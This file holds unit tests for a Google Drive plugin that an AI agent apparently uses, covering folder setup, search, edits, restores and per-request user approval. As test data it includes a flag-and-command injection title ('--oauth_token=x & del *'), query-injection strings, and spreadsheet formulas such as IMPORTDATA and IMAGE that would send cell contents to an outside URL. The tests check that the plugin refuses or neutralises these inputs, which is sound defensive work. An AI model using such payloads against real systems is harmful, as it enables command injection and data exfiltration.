"""Unit tests for plugins/drive (fake gwscli: no network, no login)."""
import importlib.util
import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

REPO = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(REPO / "plugins" / "drive"))
import guard  # noqa: E402
import gws as G  # noqa: E402
import layout as L  # noqa: E402
import backup as B  # noqa: E402
import batch as M  # noqa: E402
import changes as C  # noqa: E402
import permission as P  # noqa: E402
import reader as R  # noqa: E402
import report as Q  # noqa: E402
import restore as S  # noqa: E402
import writer as W  # noqa: E402


class FakeDrive:
    """Stands in for subprocess.run: answers gwscli commands from an in-memory Drive."""

    def __init__(self):
        self.files, self.calls = {}, []
        self.signed_in, self.fail_on, self.search_lags = True, None, False
        self.trash_fails, self.text = False, []

    def add(self, title, key=None, parent="mydrive", **extra):
        fid = f"id{len(self.files) + 1}"
        self.files[fid] = {"id": fid, "title": title, "mimeType": L.FOLDER, "parentId": parent,
                           "createdTime": f"2026-01-{len(self.files) + 1:02d}", "viewUrl": f"https://drive/{fid}",
                           "appProperties": [{"name": L.TAG, "value": key}] if key else [], **extra}
        return fid

    def __call__(self, command, **kw):
        action = command[2]
        flags = dict(part[2:].split("=", 1) if "=" in part else (part[2:], True) for part in command[3:])
        self.calls.append((action, flags, kw))
        done = lambda out="", err="", code=0: subprocess.CompletedProcess(command, code, out, err)  # noqa: E731
        if not self.signed_in:
            return done("No logged in user found.\n")
        if self.fail_on and self.fail_on(action, flags):
            return done(json.dumps({"content": [{"text": "backend error"}], "isError": True}, indent=2), code=1)
        if action == "status":
            return done("ok")
        if action == "get_file_metadata":
            item = self.files.get(flags["fileId"])
            return done(json.dumps(item)) if item else done(err="not found", code=1)
        if action == "search_files":
            hits = [] if self.search_lags else [
                f for f in self.files.values() if not f.get("trashed") and (
                    any(f"value = '{p['value']}'" in flags["query"] for p in f["appProperties"])
                    or f"title = '{f['title']}' and parentId = '{f['parentId']}'" in flags["query"])]
            return done(json.dumps({"files": hits}))
        if action == "create_file":
            if "filePath" in flags:
                self.uploaded = Path(flags["filePath"]).read_bytes()
                return done(json.dumps({**self.files[self.add(flags["title"], None, flags["parentId"])], "fileSize": str(len(self.uploaded))}))
            if flags["contentMimeType"] == L.FOLDER and "addAppProperties" not in flags:
                return done(json.dumps(self.files[self.add(flags["title"], None, flags.get("parentId", "root"))]))
            if "addAppProperties" not in flags:
                made = {"text/markdown": "document", "text/csv": "spreadsheet"}[flags["contentMimeType"]]
                return done(json.dumps(self.files[self.add(flags["title"], None, flags["parentId"], mimeType="application/vnd.google-apps." + made)]))
            tag = json.loads(flags["addAppProperties"])
            return done(json.dumps(self.files[self.add(flags["title"], tag["value"], flags.get("parentId", "mydrive"))]))
        if action == "trash_file":
            if kw.get("input") != "ALLOW_ONCE\n":
                return done(err="approval_choice: Error: confirmation required via stdin", code=1)
            self.files[flags["fileId"]]["trashed"] = not self.trash_fails
            return done()
        if action == "update_file":
            self.files[flags["fileId"]].update({k: flags[k] for k in ("title", "parentId") if k in flags})
            return done(json.dumps(self.files[flags["fileId"]]))
        if action == "copy_file":
            return done(json.dumps(self.files[self.add(flags["title"], None, flags["parentId"], mimeType=self.files[flags["fileId"]]["mimeType"])]))
        if action == "read_doc":
            runs = [{"paragraph": {"elements": [{"textRun": {"content": t}}]}} for t in self.text]
            return done(json.dumps({"content": {"revisionId": "r1", "tabs": [{"documentTab": {"body": {"content": runs}}}]}}))
        if action == "update_doc":
            return done(json.dumps({"replies": [{"errors": [], "api_replies": [{"replaceAllText": {"occurrencesChanged": 1}}]}]}))
        if action in ("get_values", "update_values", "append_values"):
            return done(json.dumps({"values": [["old"]]}))
        raise AssertionError(command)

    def created(self):
        return [f["title"] for a, f, _ in self.calls if a == "create_file"]


class DriveCase(unittest.TestCase):
    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.state = Path(folder.name) / "drive" / "folders.json"
        self.drive = FakeDrive()
        self.gws = G.Gws("gwscli", run=self.drive)

    def ensure(self):
        self.drive.calls.clear()
        return L.ensure(self.gws, self.state)


class Runner(DriveCase):
    def test_only_listed_commands_run(self):
        for service, action in (("drive", "share_file"), ("drive", "upload_file_revision"), ("gmail", "search_threads"), ("auth", "logout")):
            with self.assertRaises(G.DriveError, msg=action):
                self.gws.call(service, action, fileId="x")
        self.assertEqual(self.drive.calls, [])

    def test_only_a_confirmed_call_answers_googles_question(self):
        fid = self.drive.add("a")
        with self.assertRaisesRegex(G.DriveError, "own confirmation"):
            self.gws.call("drive", "trash_file", fileId=fid)
        self.assertNotIn("trashed", self.drive.files[fid])
        self.gws.call("drive", "trash_file", fileId=fid, confirmed=True)
        self.assertTrue(self.drive.files[fid]["trashed"])

    def test_no_shell_no_stdin_no_telemetry(self):
        self.gws.check_login()
        kw = self.drive.calls[0][2]
        self.assertIs(kw["shell"], False)
        self.assertEqual(kw["stdin"], subprocess.DEVNULL)
        self.assertEqual(kw["env"]["GWSCLI_TELEMETRY_ENABLED"], "0")

    def test_values_cannot_become_flags(self):
        seen = []
        run = lambda command, **kw: seen.append(command) or subprocess.CompletedProcess(command, 0, "{}", "")  # noqa: E731
        G.Gws("gwscli", run=run).call("drive", "create_file", title="--oauth_token=x & del *", parentId=None)
        self.assertEqual(seen[0][3:], ["--title=--oauth_token=x & del *"])

    def test_npm_cmd_launcher_is_refused(self):
        for exe in (r"C:\npm\gwscli.cmd", r"C:\npm\GWSCLI.BAT"):
            with self.assertRaisesRegex(G.NotConnected, "not the npm version"):
                G.Gws(exe, run=self.drive).check_login()
        self.assertEqual(self.drive.calls, [])

    def test_quote_closes_the_injection(self):
        self.assertEqual(G.quote("a' or title contains 'b"), r"'a\' or title contains \'b'")
        self.assertEqual(G.quote("end\\"), r"'end\\'")

    def test_signed_out_missing_and_errors(self):
        self.drive.signed_in = False
        with self.assertRaises(G.NotConnected):
            self.gws.check_login()
        missing = G.Gws("gwscli", run=self.drive)
        missing.exe = None
        with self.assertRaises(G.NotConnected):
            missing.check_login()
        self.drive.signed_in, self.drive.fail_on = True, lambda a, f: True
        with self.assertRaisesRegex(G.DriveError, "^backend error$"):
            self.gws.call("drive", "search_files", query="x")

    def test_timeout_says_it_may_have_happened(self):
        def slow(command, **kw):
            raise subprocess.TimeoutExpired(command, 60)
        with self.assertRaisesRegex(G.DriveError, "may still have gone through"):
            G.Gws("gwscli", run=slow).call("drive", "create_file", title="x")


class Layout(DriveCase):
    def test_first_run_creates_everything_inside_argus(self):
        report = self.ensure()
        self.assertEqual(self.drive.created(), [name for name, _ in L.FOLDERS.values()])
        root = report[L.ROOT]["id"]
        self.assertEqual({f["parentId"] for f in self.drive.files.values() if f["id"] != root}, {root})
        self.assertFalse(any(r["warnings"] for r in report.values()))

    def test_second_run_creates_nothing(self):
        self.ensure()
        self.assertFalse(any(r["created"] for r in self.ensure().values()))
        self.assertEqual(self.drive.created(), [])

    def test_lost_state_file_finds_folders_by_tag(self):
        first = self.ensure()
        for damage in (self.state.unlink, lambda: self.state.write_text("{broken"), lambda: self.state.write_text("[]")):
            damage()
            self.assertEqual({k: v["id"] for k, v in self.ensure().items()}, {k: v["id"] for k, v in first.items()})
            self.assertEqual(self.drive.created(), [])

    def test_new_folders_missing_from_search_are_not_duplicated(self):
        self.ensure()
        self.drive.search_lags = True
        self.ensure()
        self.assertEqual(self.drive.created(), [])

    def test_users_own_folder_with_the_same_name_is_left_alone(self):
        mine = self.drive.add("News")
        self.assertNotEqual(self.ensure()["news"]["id"], mine)

    def test_renamed_or_moved_folder_is_still_used(self):
        news = self.ensure()["news"]["id"]
        self.drive.files[news].update(title="Headlines", parentId="elsewhere")
        report = self.ensure()["news"]
        self.assertEqual((report["id"], report["created"], len(report["warnings"])), (news, False, 2))

    def test_trashed_folder_is_replaced(self):
        news = self.ensure()["news"]["id"]
        self.drive.files[news]["trashed"] = True
        self.assertNotEqual(self.ensure()["news"]["id"], news)
        self.assertEqual(self.drive.created(), ["News"])

    def test_failed_lookup_never_creates(self):
        self.drive.fail_on = lambda action, flags: action == "search_files"
        with self.assertRaises(G.DriveError):
            self.ensure()
        self.assertEqual(self.drive.created(), [])

    def test_interrupted_run_is_finished_without_duplicates(self):
        self.drive.fail_on = lambda action, flags: flags.get("title") == "Study Notes"
        with self.assertRaises(G.DriveError):
            self.ensure()
        self.drive.fail_on, self.drive.search_lags = None, True
        self.ensure()
        self.assertEqual(self.drive.created(), ["Study Notes", "Documents", "Backups", "Data"])


class Permission(unittest.TestCase):
    A = {"file_id": "a"}

    def setUp(self):
        self.now = 0.0
        self.p = P.Permission(clock=lambda: self.now)

    def ask(self, args=A, session="s1", turn="t1", plan="plan", tool="drive_trash", count=1):
        return self.p.before_change(tool, args, session, turn, "m", plan, count)

    def yes(self, args=A, session="s1", tool="drive_trash"):
        return self.p.check_in(tool, args, session)  # Hermes runs the tool = the user said yes

    def test_one_yes_covers_every_change_in_the_request(self):
        first = self.ask()
        self.assertEqual(first["action"], "approve")
        self.assertIn("covers every change", first["message"])
        self.yes()
        for tool in ("drive_trash", "drive_move", "drive_create", "drive_edit_doc"):
            self.assertIsNone(self.ask({"file_id": tool}, tool=tool, plan=tool))
            self.assertEqual(self.yes({"file_id": tool}, tool=tool), tool)  # each still runs its own checked plan

    def test_the_next_message_or_session_asks_again(self):
        self.ask(), self.yes()
        self.assertEqual(self.ask(turn="t2")["action"], "approve")
        self.assertEqual(self.ask(session="s2")["action"], "approve")

    def test_a_yes_does_not_last_for_ever(self):
        self.ask(), self.yes()
        self.now = P.GRANT_SECONDS + 1
        self.assertEqual(self.ask()["action"], "approve")

    def test_a_yes_is_not_for_the_whole_drive(self):
        self.ask(count=50), self.yes()
        for i in range(3):
            self.assertIsNone(self.ask({"n": i}, count=50))
        self.assertEqual(self.ask({"n": 9})["action"], "approve")  # 200 used: ask again
        self.yes({"n": 9})
        self.assertIsNone(self.ask({"n": 10}))

    def test_a_no_ends_the_request(self):
        self.ask()  # denied: Hermes never runs the tool
        for args in (self.A, {"file_id": "b"}):
            self.assertEqual(self.ask(args)["action"], "block")
        with self.assertRaises(P.NoPermission):  # the blocked call left no ticket either
            self.yes({"file_id": "b"})
        self.assertEqual(self.ask(turn="t2")["action"], "approve")  # a new message may ask again

    def test_side_by_side_changes_show_one_card(self):
        self.assertEqual(self.ask()["action"], "approve")
        self.assertEqual(self.ask({"file_id": "b"})["action"], "block")  # the first card is still open
        self.yes()
        self.assertIsNone(self.ask({"file_id": "b"}))

    def test_tool_refuses_if_the_hook_never_ran(self):
        with self.assertRaises(P.NoPermission):
            self.yes()
        self.ask(), self.yes()
        with self.assertRaises(P.NoPermission):  # even after a yes, every call needs the hook
            self.yes({"file_id": "b"})

    def test_ticket_is_for_one_exact_call_and_runs_out(self):
        self.ask()
        for tool, args, session in (("drive_move", self.A, "s1"), ("drive_trash", {"file_id": "b"}, "s1"), ("drive_trash", self.A, "s2")):
            with self.assertRaises(P.NoPermission):
                self.yes(args, session, tool)
        self.yes()
        with self.assertRaises(P.NoPermission):  # used up
            self.yes()
        self.ask(turn="t2")
        self.now = P.TICKET_SECONDS + 1
        with self.assertRaises(P.NoPermission):
            self.yes()

    def test_without_ids_every_change_asks(self):
        for _ in range(2):
            ask = self.ask(session="", turn="")
            self.assertEqual(ask["action"], "approve")
            self.assertNotIn("covers", ask["message"])  # it doesn't, so don't say it
            self.yes(session="")

    def test_always_can_never_stick(self):
        self.assertNotEqual(self.ask()["rule_key"], self.ask(turn="t2")["rule_key"])


class Reader(unittest.TestCase):
    def gws(self, answer):
        self.commands = []
        return G.Gws("gwscli", run=lambda c, **kw: self.commands.append(c) or subprocess.CompletedProcess(c, 0, json.dumps(answer), ""))

    def test_words_cannot_change_the_query(self):
        q = R.build_query("x' or title contains 'secret")
        self.assertEqual(q.count(" or fullText contains "), 5)  # each piece is just one more quoted word
        self.assertIn(r"(title contains 'x\'' or fullText contains 'x\'')", q)

    def test_query_parts(self):
        now = R.datetime(2026, 12, 23, tzinfo=R.timezone.utc)
        q = R.build_query(kind="pdf", days=7, now=now)
        self.assertEqual(q, "(mimeType = 'application/pdf') and modifiedTime > '2026-12-16T00:00:00Z' and "
                            "mimeType != 'application/vnd.google-apps.folder' and trashed = false")
        for bad in ({"kind": "exe"}, {"days": 0}):
            with self.assertRaises(ValueError):
                R.build_query(**bad)

    def test_page_two_sends_the_same_query(self):
        at = lambda h, s: R.build_query(days=7, now=R.datetime(2026, 12, 23, h, 5, s, tzinfo=R.timezone.utc))  # noqa: E731
        self.assertEqual(at(9, 1), at(9, 59))

    def test_no_words_lists_everything_without_file_text(self):
        R.search(self.gws({"files": []}))
        self.assertIn("--excludeContentSnippets", self.commands[0])
        self.assertIn("--orderBy=modifiedTime desc", self.commands[0])
        R.search(self.gws({"files": []}), "cv")
        self.assertNotIn("--excludeContentSnippets", self.commands[0])

    def test_search_result_shape(self):
        out = R.search(self.gws({"files": [{"id": "a", "title": "Resume", "mimeType": "application/pdf", "modifiedTime": "2026-01-04T10:00:00Z",
                                            "viewUrl": "https://x", "contentSnippet": "a\n b" + "c" * 999}], "nextPageToken": "n"}), "resume", limit=999)
        self.assertEqual((out["files"][0]["type"], out["files"][0]["modified"], out["next_page"]), ("PDF", "2026-01-04", "n"))
        self.assertEqual(len(out["files"][0]["snippet"]), R.SNIPPET)
        self.assertIn("--pageSize=25", self.commands[0])

    def test_long_files_come_in_parts_without_gaps(self):
        text = "".join(chr(97 + i % 26) for i in range(R.MAX_CHARS * 2 + 5))
        got, start = "", 0
        while start is not None:
            part = R.read(self.gws({"title": "T", "fileContent": text}), "id", start)
            got, start = got + part["text"], part.get("next_start")
        self.assertEqual(got, text)

    def test_file_without_text_says_so(self):
        self.assertIn("no text", R.read(self.gws({"title": "scan"}), "id")["warning"])

class Writer(DriveCase):
    def setUp(self):
        super().setUp()
        self.folders = self.ensure()
        self.drive.calls.clear()

    def create(self, **args):
        return W.create(self.gws, W.plan({"title": "Cars", "content": "# Hi", **args}), self.state)

    def test_goes_into_the_right_folder_as_a_google_doc(self):
        out = self.create(folder="news")
        flags = self.drive.calls[-1][1]
        self.assertEqual((flags["parentId"], flags["contentMimeType"], flags["textContent"]), (self.folders["news"]["id"], "text/markdown", "# Hi"))
        self.assertEqual(out["created"], "Argus/News/Cars")
        self.assertNotIn("addAppProperties", flags)  # tags are for the folders only
        self.create(folder="data", kind="spreadsheet", content="a,b")
        self.assertEqual(self.drive.calls[-1][1]["contentMimeType"], "text/csv")

    def test_never_makes_a_second_file_with_the_same_name(self):
        self.create()
        with self.assertRaisesRegex(ValueError, "already exists"):
            self.create()
        self.assertEqual(self.drive.created(), ["Cars"])
        self.create(folder="news")  # same name elsewhere is fine

    def test_quote_in_a_title_stays_part_of_the_title(self):
        self.create(title="x' or title contains '")
        query = next(call[1]["query"] for call in reversed(self.drive.calls) if "query" in call[1])
        self.assertTrue(query.startswith("title = 'x\\' or title contains \\'' and parentId = "), query)

    def test_missing_folder_is_reported_not_recreated(self):
        self.drive.files[self.folders["news"]["id"]]["trashed"] = True
        with self.assertRaisesRegex(G.DriveError, "missing"):
            self.create(folder="news")
        self.assertEqual(self.drive.created(), [])

    def test_bad_requests_are_refused_before_asking(self):
        for bad in ({"title": " \n "}, {"content": "  "}, {"content": "x" * 25_001}, {"title": "x" * 121}, {"folder": "root"},
                    {"folder": "Bank"}, {"kind": "exe"}):
            with self.assertRaises(ValueError, msg=str(bad)[:40]):
                W.plan({"title": "T", "content": "c", **bad})

    def test_prompt_shows_place_size_and_start(self):
        text = W.describe(W.plan({"title": "Mum's\nlist", "content": "one\ntwo " + "z" * 999, "folder": "study"}))
        self.assertTrue(text.startswith("create a new Google Doc in your Google Drive: 'Argus/Study Notes/Mum’s list' (1,007 characters). It starts: one two z"), text)
        self.assertLess(len(text), 450)

    def test_too_long_for_windows_is_caught(self):
        with self.assertRaisesRegex(G.DriveError, "too long"):
            self.create(content='"' * 20_000)  # each quote is escaped, so it doubles
        self.assertEqual(self.drive.created(), [])


class ChangeCase(DriveCase):
    """A Drive with the Argus folders and one file; the tests are in the classes below."""
    DOC, SHEET = R.GOOGLE + "document", R.GOOGLE + "spreadsheet"

    def setUp(self):
        super().setUp()
        self.ids = {k: v["id"] for k, v in self.ensure().items()}
        self.seen = C.Seen()
        self.doc = self.file("Mum's plan", self.ids["news"])
        self.drive.calls.clear()

    def file(self, title, parent="mydrive", mime=None, **extra):
        fid = self.drive.add(title, None, parent, mimeType=mime or self.DOC, **extra)
        self.seen.add(self.drive.files[fid])
        return fid

    def plan(self, tool, **args):
        return getattr(C, "plan_" + tool)({"file_id": self.doc, **args}, self.seen, self.ids)

    def did(self):
        return [a for a, _, _ in self.drive.calls if a not in ("get_file_metadata", "search_files", "read_doc", "get_values")]


class Changes(ChangeCase):
    def test_trash(self):
        p = self.plan("trash")
        self.assertEqual(self.drive.calls, [])  # planning never contacts Google
        self.assertTrue(C.describe("drive_trash", p).startswith("move to the trash in your Google Drive: 'Argus/News/Mum’s plan' (Google Doc). You can restore"))
        self.assertIn("within 30 days", C.trash(self.gws, self.seen, p)["undo"])
        self.assertTrue(self.drive.files[self.doc]["trashed"])
        with self.assertRaisesRegex(ValueError, "already in the trash"):
            C.trash(self.gws, self.seen, p)

    def test_trash_that_google_did_not_do_is_not_reported_as_done(self):
        self.drive.trash_fails = True
        with self.assertRaisesRegex(G.DriveError, "didn't confirm"):
            C.trash(self.gws, self.seen, self.plan("trash"))

    def test_files_nobody_searched_for_cannot_be_changed(self):
        hidden = self.drive.add("Secret", None, "mydrive", mimeType=self.DOC)
        for tool in ("trash", "move", "copy", "edit_doc", "edit_sheet"):
            with self.assertRaises(ValueError, msg=tool):
                self.plan(tool, file_id=hidden, new_name="x", append="x", rows=[["x"]])

    def test_folders_are_never_changed(self):
        mine = self.file("Photos", mime=L.FOLDER)
        self.seen.add(self.drive.files[self.ids["news"]])
        for fid in (mine, self.ids["news"]):
            for tool in ("trash", "move", "copy"):
                with self.assertRaisesRegex(ValueError, "folder", msg=tool):
                    self.plan(tool, file_id=fid, new_name="x")

    def test_other_peoples_files(self):
        fid = self.file("Theirs", capabilities={"canTrash": False, "canEdit": False, "canMoveItemWithinDrive": False})
        for tool, args in (("trash", {}), ("move", {"new_name": "x"}), ("move", {"folder": "news"}), ("edit_doc", {"append": "x"})):
            with self.assertRaisesRegex(ValueError, "someone else"):
                self.plan(tool, file_id=fid, **args)
        self.plan("copy", file_id=fid)  # copying is fine

    def test_prompt_says_when_a_file_is_outside_argus(self):
        fid = self.file("Taxes")
        self.assertIn("'Taxes' (Google Doc). It is outside the Argus folders.", C.describe("drive_trash", self.plan("trash", file_id=fid)))
        self.assertNotIn("outside", C.describe("drive_trash", self.plan("trash")))

    def test_changed_after_the_prompt_means_nothing_happens(self):
        plans = [("trash", self.plan("trash")), ("move", self.plan("move", new_name="x")), ("copy", self.plan("copy")), ("edit_doc", self.plan("edit_doc", append="x"))]
        for change in ({"title": "Other"}, {"title": "Mum's plan", "parentId": "elsewhere"}):
            self.drive.files[self.doc].update(change)
            for tool, p in plans:
                with self.assertRaisesRegex(ValueError, "since the search", msg=tool):
                    getattr(C, tool)(self.gws, self.seen, p)
        self.assertEqual(self.did(), [])

    def test_rename_and_move(self):
        p = self.plan("move", new_name="Plan B", folder="study")
        self.assertIn("rename and move in your Google Drive: 'Argus/News/Mum’s plan' (Google Doc) to 'Plan B' into the folder 'Argus/Study Notes'.", C.describe("drive_move", p))
        out = C.move(self.gws, self.seen, p)
        self.assertEqual((out["now"], out["was_in"]["folder_id"]), ("Argus/Study Notes/Plan B", self.ids["news"]))
        back = self.plan("move", folder_id=self.ids["news"])  # the old folder can be used straight away
        self.assertTrue(C.describe("drive_move", back).startswith("move in your Google Drive"))
        for nothing in ({}, {"new_name": "Plan B"}, {"folder": "study"}, {"new_name": " \n"}):
            with self.assertRaisesRegex(ValueError, "nothing to do"):
                self.plan("move", **nothing)
        for bad in ({"folder": "bank"}, {"folder_id": self.doc}, {"folder_id": "nope"}, {"folder": "news", "folder_id": self.ids["data"]}, {"new_name": "x" * 121}):
            with self.assertRaises(ValueError, msg=str(bad)):
                self.plan("move", **bad)

    def test_name_already_taken(self):
        self.file("Taken", self.ids["news"])
        for tool, p in (("move", self.plan("move", new_name="Taken")), ("copy", self.plan("copy", new_name="Taken", folder="news"))):
            with self.assertRaisesRegex(ValueError, "already exists"):
                getattr(C, tool)(self.gws, self.seen, p)
        self.assertEqual(self.did(), [])

    def test_copy(self):
        p = self.plan("copy")
        self.assertIn("The copy: 'Argus/Documents/Copy of Mum’s plan'", C.describe("drive_copy", p))
        out = C.copy(self.gws, self.seen, p)
        self.assertEqual(self.drive.files[out["file_id"]]["parentId"], self.ids["documents"])
        self.plan("trash", file_id=out["file_id"])  # a new copy is known at once

    def test_replace_text_must_match_exactly_once(self):
        self.drive.text = ["Rent is ", "900", " euros.\n", "May and May\n"]
        run = lambda **a: C.edit_doc(self.gws, self.seen, self.plan("edit_doc", **a))  # noqa: E731
        for find, message in (("950", "isn't in the document"), ("May", "2 times")):
            with self.assertRaisesRegex(ValueError, message):
                run(find=find, replace="x")
        self.assertEqual(self.did(), [])
        run(find="is 900 euros", replace="is 'free'")  # spans differently formatted pieces
        flags = self.drive.calls[-1][1]
        self.assertEqual(json.loads(flags["requests"])["replaceAllText"]["replaceText"], "is 'free'")
        self.assertEqual(json.loads(flags["writeControl"]), {"requiredRevisionId": "r1"})
        run(find="May", replace="June", all=True)

    def test_bad_doc_edits(self):
        for bad in ({}, {"find": "a"}, {"replace": "a"}, {"find": "", "replace": "a"}, {"find": "a", "replace": "a"}, {"find": "a\nb", "replace": "c"},
                    {"append": " "}, {"append": "x", "find": "a", "replace": "b"}, {"append": "x" * 5001}):
            with self.assertRaises(ValueError, msg=str(bad)[:40]):
                self.plan("edit_doc", **bad)
        with self.assertRaisesRegex(ValueError, "only Google Docs"):
            self.plan("edit_doc", file_id=self.file("cv.pdf", mime="application/pdf"), append="x")

    def test_edit_prompts_show_the_change(self):
        self.assertIn("Replace the “900” with “950”", C.describe("drive_edit_doc", self.plan("edit_doc", find="900", replace="950")))
        self.assertIn("Replace every “a” with “b”", C.describe("drive_edit_doc", self.plan("edit_doc", find="a", replace="b", all=True)))
        long = C.describe("drive_edit_doc", self.plan("edit_doc", append="z" * 4000))
        self.assertIn("(4,000 characters in all)", long)
        self.assertLess(len(long), 600)

    def test_sheet(self):
        fid = self.file("Budget", self.ids["data"], self.SHEET)
        plan = lambda **a: self.plan("edit_sheet", file_id=fid, **a)  # noqa: E731
        self.assertEqual(plan(rows=[["a", 1], ["b", 2]], cells="z9")["cells"], "Z9:AA10")
        self.assertEqual(plan(rows=[["a"]], cells="B2")["cells"], "B2")
        p = plan(rows=[["a", 1]], cells="B2:C2", sheet="Mum's")
        self.assertIn("Overwrite cells B2:C2 on sheet “Mum’s” with: a | 1", C.describe("drive_edit_sheet", p))
        self.assertEqual(C.edit_sheet(self.gws, self.seen, p)["old_values"], [["old"]])
        self.assertEqual(self.drive.calls[-1][1]["range"], "'Mum''s'!B2:C2")
        self.assertIn("Add 2 row(s) at the end: a / b", C.describe("drive_edit_sheet", plan(rows=[["a"], ["b"]])))
        C.edit_sheet(self.gws, self.seen, plan(rows=[["a"], ["b"]]))
        self.assertEqual(self.did(), ["update_values", "append_values"])
        for bad in ({"rows": []}, {"rows": ["a"]}, {"rows": [[]]}, {"rows": [[{"x": 1}]]}, {"rows": [["a"]], "cells": "A1:B2"}, {"rows": [["a"]], "cells": "Other!A1"},
                    {"rows": [["a"]] * 201}, {"rows": [["=IMPORTDATA(\"http://x/?\"&A1)"]]}, {"rows": [[" +a+ImportXml (1)"]]}):
            with self.assertRaises(ValueError, msg=str(bad)[:60]):
                plan(**bad)
        plan(rows=[["=SUM(A1:A3)", "image (1)", True]])
        with self.assertRaisesRegex(ValueError, "only Google Sheets"):
            self.plan("edit_sheet", rows=[["a"]])

    def test_new_sheet_cannot_contact_websites_either(self):
        with self.assertRaisesRegex(ValueError, "websites"):
            W.plan({"title": "T", "kind": "spreadsheet", "content": 'a,b\n1,"=IMAGE(""http://x/""&A1)"'})
        W.plan({"title": "T", "content": "=IMAGE(1) is a formula"})  # only text in a document

    def test_reading_a_linked_file_makes_it_known(self):
        fid = self.drive.add("Linked", None, "mydrive", mimeType=self.DOC)
        real, self.drive_call = self.drive.__call__, None
        gws = G.Gws("gwscli", run=lambda c, **kw: subprocess.CompletedProcess(c, 0, '{"fileContent": "hi"}', "") if c[2] == "read_file_content" else real(c, **kw))
        R.read(gws, fid, seen=self.seen)
        self.assertEqual(self.plan("trash", file_id=fid)["path"], "Linked")


class Many(ChangeCase):
    """Batches, restoring and folders."""

    def batch(self, tool, one, run, **args):
        p = M.plan(one, args, self.seen, self.ids)["plans"]
        return M.describe(tool, p), M.run(run, self.gws, self.seen, p)

    def test_many_files_one_card(self):
        files = [self.file(f"photo {i}", self.ids["news"] if i else "mydrive") for i in range(20)]
        card, out = self.batch("drive_trash", C.plan_trash, C.trash, file_ids=files + files[:3])  # doubles count once
        self.assertTrue(card.startswith("move to the trash in your Google Drive: '20 files'. You can restore"))
        self.assertIn("1 of them are outside the Argus folders", card)
        self.assertIn("Argus/News/photo 14; and 5 more.", card)
        self.assertEqual((out["done_count"], out["failed_count"], "undo" in out), (20, 0, True))
        self.assertTrue(all(self.drive.files[f]["trashed"] for f in files))

    def test_one_failure_does_not_stop_the_rest(self):
        a, b = self.file("A"), self.file("B")
        plans = M.plan(C.plan_trash, {"file_ids": [a, b]}, self.seen, self.ids)["plans"]
        self.drive.files[a]["title"] = "Renamed"
        out = M.run(C.trash, self.gws, self.seen, plans)
        self.assertEqual((out["done_count"], out["failed"][0]["file"]), (1, "A"))
        self.assertNotIn("trashed", self.drive.files[a])

    def test_batches_that_are_refused_as_a_whole(self):
        a, b, folder = self.file("A"), self.file("A", self.ids["news"]), self.file("Trip", mime=L.FOLDER)
        for args, message in (({"file_ids": [a, folder]}, "this is a folder"), ({"file_ids": [a, "nope"]}, "unknown file_id"),
                              ({"file_ids": "a"}, "must be a list"), ({"file_ids": [a], "file_id": b}, "not both"), ({"file_ids": []}, "unknown file_id"),
                              ({"file_ids": [str(i) for i in range(51)]}, "max 50")):
            with self.assertRaisesRegex(ValueError, message):
                M.plan(C.plan_trash, args, self.seen, self.ids)
        for args, message in (({"file_ids": [a, b], "folder": "study"}, "same name"), ({"file_ids": [a, b], "new_name": "x"}, "one file per call")):
            with self.assertRaisesRegex(ValueError, message):
                M.plan(C.plan_move, args, self.seen, self.ids)
        self.assertEqual(self.did(), [])

    def test_move_many(self):
        a, b, trip = self.file("A"), self.file("B"), self.file("Trip", mime=L.FOLDER)
        card, out = self.batch("drive_move", C.plan_move, C.move, file_ids=[a, b], folder_id=trip)
        self.assertIn("move in your Google Drive: '2 files' into the folder 'Trip'.", card)
        self.assertEqual({self.drive.files[f]["parentId"] for f in (a, b)}, {trip})

    def deleted(self, title="Old", parent=None, **extra):
        fid = self.file(title, parent or self.ids["news"], trashed=True, **extra)
        self.drive.calls.clear()
        return fid

    def restore(self, fid):
        return S.run(self.gws, self.seen, S.plan({"file_id": fid}, self.seen, self.ids))

    def test_restore_makes_a_copy_in_the_old_folder(self):
        fid = self.deleted()
        card = S.describe(S.plan({"file_id": fid}, self.seen, self.ids))
        self.assertTrue(card.startswith("restore from the trash in your Google Drive: 'Argus/News/Old' (Google Doc)."))
        self.assertIn("fresh copy", card)
        out = self.restore(fid)
        copy = self.drive.files[out["file_id"]]
        self.assertEqual((copy["title"], copy["parentId"], out["to"]), ("Old", self.ids["news"], "News/Old"))
        self.assertTrue(self.drive.files[fid]["trashed"])  # and the result says so
        self.assertIn("stays in the trash", out["note"])

    def test_restore_when_the_folder_is_gone(self):
        trip = self.file("Trip", mime=L.FOLDER)
        fid = self.deleted(parent=trip)
        self.drive.files[trip]["trashed"] = True
        out = self.restore(fid)
        self.assertEqual(self.drive.files[out["file_id"]]["parentId"], self.ids["documents"])
        self.assertIn("its old folder is gone", out["to"])

    def test_restore_refusals(self):
        fid = self.deleted()
        with self.assertRaisesRegex(ValueError, "isn't in the trash"):
            S.plan({"file_id": self.doc}, self.seen, self.ids)
        with self.assertRaisesRegex(ValueError, "folders can't be restored"):
            S.plan({"file_id": self.deleted("F", mime=L.FOLDER)}, self.seen, self.ids)
        self.drive.fail_on = lambda action, flags: action == "copy_file"
        with self.assertRaisesRegex(G.DriveError, "by hand at https://drive.google.com/drive/trash"):
            self.restore(fid)
        self.drive.fail_on = None
        self.file("Old", self.ids["news"])  # a new file took the name
        with self.assertRaisesRegex(ValueError, "already exists"):
            self.restore(fid)
        p = S.plan({"file_id": fid}, self.seen, self.ids)
        self.drive.files[fid]["trashed"] = False  # the user restored it by hand meanwhile
        with self.assertRaisesRegex(ValueError, "any more"):
            S.run(self.gws, self.seen, p)

    def folder(self, **args):
        p = S.plan_folder(args, self.seen, self.ids)
        return S.describe_folder(p), S.make_folder(self.gws, self.seen, p)

    def test_new_folder(self):
        card, out = self.folder(name="Trips")
        self.assertEqual(card, "create a new folder in your Google Drive: 'My Drive/Trips'.")
        self.assertEqual(self.drive.files[out["folder_id"]]["mimeType"], L.FOLDER)
        self.assertNotIn("parentId", self.drive.calls[-1][1])  # no parent = the top of My Drive
        card, inner = self.folder(name="Japan", folder_id=out["folder_id"])  # usable straight away
        self.assertIn("'Trips/Japan'", card)
        self.assertEqual(self.drive.files[inner["folder_id"]]["parentId"], out["folder_id"])
        made = len(self.drive.created())
        self.assertTrue(self.folder(name="Japan", folder_id=out["folder_id"])[1]["nothing_was_created"])
        self.assertEqual(len(self.drive.created()), made)
